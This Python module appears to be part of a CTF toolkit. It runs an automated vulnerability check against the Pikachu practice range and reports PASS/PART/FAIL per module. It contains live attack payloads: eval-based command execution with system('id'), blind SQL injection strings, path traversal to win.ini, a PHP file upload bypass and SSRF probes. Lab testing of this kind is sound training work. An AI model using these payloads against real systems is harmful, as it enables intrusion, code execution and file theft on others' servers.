"""pikachu 靶场专项跑测：按模块路径分发到对应工具，输出 PASS / PART / FAIL 表。

    python ctf.py pikachu http://<pikachu-host>/pikachu/

判据说明（pikachu 是练习靶场，没有 flag，所以按"漏洞是否成立"判）：
  PASS  注入/包含/执行/重定向/SSRF 等原语确实生效，有回显或响应差异证据
  PART  接口可控但被环境限制（open_basedir、软 404）或只验证到一半
  FAIL  没有任何差异
"""
from __future__ import annotations

import re

from .cmdi import Cmdi
from .csrf import CSRF
from .lfi import LFI
from .sqlx import SQLi
from .upload import Upload, multipart
from .urlnav import UrlNav
from .util import Budget, Run, hit, say
from .util import strip_tags
from .web import Session
from .xss import XSS


def _btn(obj, name: str = "submit"):
    """pikachu 每个表单都要带按钮字段（isset($_GET['submit']) 才进业务逻辑）。"""
    obj.extra = {name: name}
    return obj


def _plain(html: str) -> str:
    return re.sub(r"\s+", " ", strip_tags(html)).strip()


def _eval_rce(base: str, run: Run) -> tuple[str, str]:
    s = Session(timeout=8)
    r = s.post(base + "rce/rce_eval.php", data={"txt": "system('id');", "submit": "submit"})
    run.harvest(r.text)
    if re.search(r"uid=\d+\(|gid=\d+\(", r.text):
        return "PASS", "system('id') 回显"
    r2 = s.post(base + "rce/rce_eval.php", data={"txt": "phpinfo();", "submit": "submit"})
    if "PHP Version" in r2.text:
        return "PASS", "phpinfo() 回显"
    return "FAIL", "eval 无回显"


def _blind(base: str, run: Run) -> tuple[str, str]:
    s = Session(timeout=8)
    u = base + "sqli/sqli_blind_b.php"
    a = s.get(u, params={"name": "kobe' and 1=1#", "submit": "submit"}).text
    b = s.get(u, params={"name": "kobe' and 1=2#", "submit": "submit"}).text
    if a != b:
        return "PASS", f"1=1/{len(a)}B vs 1=2/{len(b)}B"
    return "FAIL", "布尔无差异"


def _lfi(base: str, run: Run) -> tuple[str, str]:
    """fi_local 是下拉选文件：能读出别的文件内容即包含生效（跨目录被 open_basedir 拦）。"""
    s = Session(timeout=8)
    u = base + "fileinclude/fi_local.php"
    seen = {}
    for f in ("file1.php", "file2.php", "file3.php"):
        t = _plain(s.get(u, params={"filename": f, "submit": "submit"}).text)
        seen[f] = len(t)
    if len(set(seen.values())) > 1:
        return "PASS", f"包含生效 {seen}"
    r = _btn(LFI(u, "filename", budget=40, out=run), "submit").run_all()
    return ("PASS" if r else "FAIL"), (run.flags[0][:40] if run.flags else "包含无回显")


def _ssrf(base: str, run: Run) -> tuple[str, str]:
    """让服务端请求它自己：响应里套了整页 → 确认 SSRF。"""
    s = Session(timeout=8)
    u = base + "ssrf/ssrf_curl.php"
    base_len = len(s.get(u, params={"url": "", "submit": "submit"}).text)
    tgt = base.replace("/vul/", "/")
    r = s.get(u, params={"url": tgt, "submit": "submit"})
    if len(r.text) > base_len + 5000:
        return "PASS", f"回显自身首页 {len(r.text)}B（基线 {base_len}B）"
    r2 = s.get(u, params={"url": "http://127.0.0.1:80", "submit": "submit"})
    if len(r2.text) != base_len:
        return "PART", f"127.0.0.1 有响应差异 {len(r2.text)}B"
    return "FAIL", "无 SSRF 回显"


def _download(base: str, run: Run) -> tuple[str, str]:
    s = Session(timeout=8)
    u = base + "unsafedownload/execdownload.php"
    png = s.get(u, params={"filename": "kb.png"})
    trav = s.get(u, params={"filename": "../../../../windows/win.ini"})
    if "PNG" in png.text[:8] or png.text.startswith("\x89PNG"):
        if "[fonts]" in trav.text or "for 16-bit app support" in trav.text:
            return "PASS", "任意文件下载：win.ini 读出"
        return "PART", f"下载接口可控 filename（越界被 open_basedir 拦，{len(trav.text)}B）"
    return "FAIL", "下载接口无响应"


def _dirl(base: str, run: Run) -> tuple[str, str]:
    s = Session(timeout=8)
    u = base + "dir/dir_list.php"
    a = len(s.get(u, params={"title": "truman.php"}).text)
    b = len(s.get(u, params={"title": "../../../../windows/win.ini"}).text)
    if a != b:
        return "PART", f"title 可注入（{a}B vs {b}B，越界被拦）"
    return "FAIL", "title 无差异"


def _upload(base: str) -> tuple[str, str]:
    """clientcheck 只在前端拦后缀：直接 POST 一个 .php，看落地与解析。"""
    act = base + "unsafeupload/clientcheck.php"
    body, ct = multipart("uploadfile", "pk.php", "image/png",
                         b"<?php echo 'CTFXOK9'; ?>", {"submit": "submit"})
    r = Session(timeout=10).request("POST", act, data=body, headers={"Content-Type": ct})
    m = re.search(r"路径为[：:]\s*([\w./-]+\.php)", r.text)
    if not m:
        return "FAIL", "未见上传成功回显"
    url = base + "unsafeupload/" + m.group(1)
    rr = Session(timeout=10).get(url)
    if "CTFXOK9" in rr.text:
        return "PASS", f"RCE {url}"
    return "PART", f"落地 {m.group(1)}，访问 {rr.status}（靶场 PHP 未正常解析）"


def run_pikachu(root: str) -> int:
    base = root.rstrip("/") + "/vul/"
    s = Session(timeout=8)
    idx = s.get(root).text
    mods = sorted(set(re.findall(r"href=['\"](vul/[^'\"]+)", idx)))
    say(f"靶场 {root}   发现 {len(mods)} 个模块页")

    rows: list[tuple[str, str, str]] = []

    def case(name: str, fn):
        run = Run(name)
        try:
            st, note = fn(run)
        except Exception as e:  # noqa: BLE001
            st, note = "FAIL", f"{type(e).__name__}: {e}"[:56]
        rows.append((name, st, note))

    def sql(url: str, param: str, method: str = "get"):
        def _f(run: Run):
            o = _btn(SQLi(url, param, budget=45, out=run, method=method))
            o.run_all()
            if o.injected and o.cols:
                return "PASS", f"列数 {o.cols} 回显 {o.echocol} 库 {o.db}"
            return ("PART" if o.injected else "FAIL"), f"injected={o.injected} cols={o.cols}"
        return _f

    case("SQL 字符型 GET", sql(base + "sqli/sqli_str.php", "name"))
    case("SQL 数字型 POST", sql(base + "sqli/sqli_id.php", "id", "post"))
    case("SQL 搜索型", sql(base + "sqli/sqli_search.php", "name"))
    case("SQL 盲注(布尔)", lambda r: _blind(base, r))
    case("命令注入 ping", lambda r: (
        lambda o: ("PASS", "ping 回显") if o.run_all() else ("FAIL", "无回显"))(
        _btn(Cmdi(base + "rce/rce_ping.php", "ipaddress", budget=40, out=r, method="post"))))
    case("命令执行 eval", lambda r: _eval_rce(base, r))
    case("文件包含(本地)", lambda r: _lfi(base, r))
    case("XSS 反射 GET", lambda r: (
        lambda o: ("PASS", "script 原样回显") if o.run_all() else ("FAIL", "未回显"))(
        _btn(XSS(base + "xss/xss_reflected_get.php", "message", budget=30, out=r, method="get"))))
    case("XSS 存储 POST", lambda r: (
        lambda o: ("PASS", "入库回显") if o.run_all() else ("FAIL", "未回显"))(
        _btn(XSS(base + "xss/xss_stored.php", "message", budget=30, out=r, method="post"))))
    case("URL 重定向", lambda r: (
        lambda o: ("PASS", "Location 可控") if o.redirect() else ("FAIL", "无跳转"))(
        UrlNav(base + "urlredirect/urlredirect.php", "url", budget=30, out=r)))
    case("SSRF curl", lambda r: _ssrf(base, r))
    case("任意文件下载", lambda r: _download(base, r))
    case("目录遍历(dir_list)", lambda r: _dirl(base, r))
    case("文件上传(clientcheck)", lambda r: _upload(base))
    case("CSRF", lambda r: (
        lambda o: ("PASS", "无 token 状态变更 + SameSite 未设") if o.run_all() else ("FAIL", "有防护"))(
        CSRF(base + "csrf/csrfget/csrf_get_login.php", budget=30, out=r)))

    print("\n  模块                      结果   证据")
    print("  " + "-" * 66)
    order = {"PASS": 0, "PART": 1, "FAIL": 2}
    for name, st, note in rows:
        print(f"  {name:<24} {st:<6} {note}")
    print("  " + "-" * 66)
    ok = sum(1 for _, st, _ in rows if st == "PASS")
    part = sum(1 for _, st, _ in rows if st == "PART")
    print(f"  通过 {ok} / 部分 {part} / 共 {len(rows)}")
    return 0 if ok + part == len(rows) else 1
